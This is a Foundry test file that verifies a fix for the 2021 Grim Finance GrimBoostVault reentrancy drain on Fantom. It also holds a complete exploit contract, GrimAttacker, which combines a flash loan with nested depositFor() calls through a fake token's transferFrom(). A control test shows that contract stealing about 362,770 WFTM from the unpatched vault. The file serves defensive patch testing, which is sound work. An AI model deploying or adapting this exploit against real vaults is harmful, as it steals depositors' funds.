// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Grim Finance GrimBoostVault drain (Fantom, Dec 2021).
//
// GrimBoostVault 0x6601...36bF is verified on FtmScan, but the Playground bundle has no
// source for it (the Etherscan V2 API does not serve Fantom), so this is a forge-only patch.
// patch/build-runtime.py compiles patch/src/GrimBoostVault.sol with the verified settings
// (solc 0.6.12, optimizer 200 runs) into patch/runtime/<vault>.hex; the test etches it.
// The fix, in depositFor():
//
//     function depositFor(address token, uint _amount,address user ) public nonReentrant {
//         require(token == address(want()), "!token");
//
// Run offline: _shared/run_poc.sh 2021-12-Grim_exp --match-path test/Grim_patch.sol -vv

address constant BTC = 0x321162Cd933E2Be498Cd2267a90534A804051b11;
address constant WFTM = 0x21be370D5312f44cB42ce377BC9b8a0cEF1A4C83;
address constant ROUTER = 0x16327E3FbDaCA3bcF7E38F5Af2599D2DDc33aE52;
address constant BTC_WFTM = 0x279b2c897737a50405ED2091694F225D83F2D3bA; // Spirit LP = want()
address constant BEETHOVEN_VAULT = 0x20dd72Ed959b6147912C2e529F0a0C651c33c9ce;
address constant GRIM_VAULT = 0x660184CE8AF80e0B1e5A1172A16168b15f4136bF;

/// The attack from test/Grim_exp.sol (ContractTest), moved into its own contract so it can
/// run against both versions. Same flash loan, same 7 nested depositFor() calls.
contract GrimAttacker {
    IERC20 btc = IERC20(BTC);
    IWFTM wftm = IWFTM(payable(WFTM));
    IUniswapV2Router router = IUniswapV2Router(payable(ROUTER));
    IPancakePair btc_wftm = IPancakePair(BTC_WFTM);
    IBeethovenVault beethovenVault = IBeethovenVault(BEETHOVEN_VAULT);
    IGrimBoostVault grimBoostVault = IGrimBoostVault(GRIM_VAULT);
    uint256 btcLoanAmount = 30 * 1e8;
    uint256 wftmLoanAmount = 937_830 * 1e18;
    uint256 reentrancySteps = 7;
    uint256 lpBalance;

    function run() external {
        IERC20[] memory loanTokens = new IERC20[](2);
        loanTokens[0] = wftm;
        loanTokens[1] = btc;
        uint256[] memory loanAmounts = new uint256[](2);
        loanAmounts[0] = wftmLoanAmount;
        loanAmounts[1] = btcLoanAmount;
        beethovenVault.flashLoan(IFlashLoanRecipient(address(this)), loanTokens, loanAmounts, "0x");
    }

    function receiveFlashLoan(
        IERC20[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory
    ) public {
        wftm.approve(ROUTER, wftmLoanAmount);
        btc.approve(ROUTER, btcLoanAmount);
        router.addLiquidity(BTC, WFTM, btcLoanAmount, wftmLoanAmount, 0, 0, address(this), block.timestamp);

        btc_wftm.approve(GRIM_VAULT, 2 ** 256 - 1);
        lpBalance = btc_wftm.balanceOf(address(this));
        grimBoostVault.depositFor(address(this), lpBalance, address(this));

        grimBoostVault.withdrawAll();

        lpBalance = btc_wftm.balanceOf(address(this));
        btc_wftm.transfer(BTC_WFTM, lpBalance);
        btc_wftm.burn(address(this));

        for (uint256 i = 0; i < tokens.length; ++i) {
            tokens[i].transfer(BEETHOVEN_VAULT, amounts[i] + feeAmounts[i]);
        }
    }

    // The vault calls token.transferFrom() with token == this contract: re-enter depositFor().
    function transferFrom(address, address, uint256) public {
        reentrancySteps -= 1;
        if (reentrancySteps > 0) {
            grimBoostVault.depositFor(address(this), lpBalance, address(this));
        } else {
            grimBoostVault.depositFor(BTC_WFTM, lpBalance, address(this));
        }
    }
}

contract GrimPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x660184ce8af80e0b1e5a1172a16168b15f4136bf.hex";

    IGrimBoostVault vault = IGrimBoostVault(GRIM_VAULT);
    IERC20 shares = IERC20(GRIM_VAULT);
    IERC20 lp = IERC20(BTC_WFTM);
    IERC20 wftm = IERC20(WFTM);
    IERC20 btc = IERC20(BTC);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8552", 25_345_002); // same fork block as the PoC
        vm.label(GRIM_VAULT, "GrimBoostVault");
        vm.label(BTC_WFTM, "Spirit BTC/WFTM LP");
    }

    function _applyPatch() internal {
        vm.etch(GRIM_VAULT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// An honest LP holder: adds liquidity on SpiritSwap with dealt BTC + WFTM.
    function _lpFor(address who) internal returns (uint256 amount) {
        deal(BTC, who, 1e8); // 1 anyBTC
        deal(WFTM, who, 100_000 ether);
        vm.startPrank(who);
        btc.approve(ROUTER, type(uint256).max);
        wftm.approve(ROUTER, type(uint256).max);
        IUniswapV2Router(payable(ROUTER)).addLiquidity(BTC, WFTM, 1e8, 100_000 ether, 0, 0, who, block.timestamp);
        vm.stopPrank();
        amount = lp.balanceOf(who);
    }

    /// Control: on the original vault the nested depositFor() calls mint shares for LP that never
    /// arrived; the attacker redeems them and keeps ~362,770 WFTM after repaying the flash loan.
    function test_vulnerable_reentrantDepositForDrainsVault() public {
        uint256 poolBefore = vault.balance();
        uint256 supplyBefore = shares.totalSupply();

        GrimAttacker attacker = new GrimAttacker();
        attacker.run();

        uint256 profit = wftm.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: vault balance() before (LP)", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault balance() after  (LP)", vault.balance(), 18);
        emit log_named_decimal_uint("vulnerable: attacker WFTM profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: attacker anyBTC profit", btc.balanceOf(address(attacker)), 8);
        assertEq(profit, 362_770_590_819_615_422_480_573, "WFTM profit as in the PoC");
        assertLt(vault.balance(), poolBefore, "vault lost LP that belonged to other depositors");
        assertEq(shares.totalSupply(), supplyBefore, "attacker's inflated shares were all burned on withdraw");
    }

    /// Patched: the first depositFor(attacker, ...) is rejected before any external call, the whole
    /// flash-loan transaction reverts, and the vault keeps every LP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = vault.balance();
        uint256 supplyBefore = shares.totalSupply();

        GrimAttacker attacker = new GrimAttacker();
        vm.expectRevert(bytes("!token"));
        attacker.run();

        emit log_named_decimal_uint("patched: vault balance() (LP)", vault.balance(), 18);
        emit log_named_decimal_uint("patched: attacker WFTM", wftm.balanceOf(address(attacker)), 18);
        assertEq(vault.balance(), poolBefore, "vault keeps its LP");
        assertEq(shares.totalSupply(), supplyBefore, "no shares minted");
        assertEq(shares.balanceOf(address(attacker)), 0);
        assertEq(wftm.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(btc.balanceOf(address(attacker)), 0);
    }

    /// Patched: an honest depositFor() with the real want() token still credits the named user
    /// the same shares deposit() would, and that user can withdraw the LP again.
    function test_patched_depositForWantStillWorks() public {
        _applyPatch();
        address payer = makeAddr("payer");
        address user = makeAddr("user");
        uint256 amount = _lpFor(payer);
        assertGt(amount, 0);

        uint256 poolBefore = vault.balance();
        uint256 supplyBefore = shares.totalSupply();
        vm.startPrank(payer);
        lp.approve(GRIM_VAULT, amount);
        vault.depositFor(BTC_WFTM, amount, user);
        vm.stopPrank();

        uint256 minted = shares.balanceOf(user);
        uint256 credited = vault.balance() - poolBefore;
        emit log_named_decimal_uint("patched: LP deposited", amount, 18);
        emit log_named_decimal_uint("patched: LP credited to the pool", credited, 18);
        emit log_named_decimal_uint("patched: shares minted to user", minted, 18);
        assertEq(lp.balanceOf(payer), 0, "payer paid the LP");
        assertEq(shares.balanceOf(payer), 0, "shares go to the named user");
        assertEq(minted, (credited * supplyBefore) / poolBefore, "standard share formula");

        vm.prank(user);
        vault.withdrawAll();
        uint256 back = lp.balanceOf(user);
        emit log_named_decimal_uint("patched: LP withdrawn by user", back, 18);
        assertEq(shares.balanceOf(user), 0);
        assertApproxEqRel(back, amount, 0.01e18, "user gets the deposit back (within 1%)");
        assertLe(back, amount, "no more than was deposited");
    }

    /// Patched: the ordinary deposit() path is unchanged and still works.
    function test_patched_depositStillWorks() public {
        _applyPatch();
        address user = makeAddr("user");
        uint256 amount = _lpFor(user);
        vm.startPrank(user);
        lp.approve(GRIM_VAULT, amount);
        vault.deposit(amount);
        assertGt(shares.balanceOf(user), 0);
        vault.withdrawAll();
        vm.stopPrank();
        assertApproxEqRel(lp.balanceOf(user), amount, 0.01e18);
    }
}
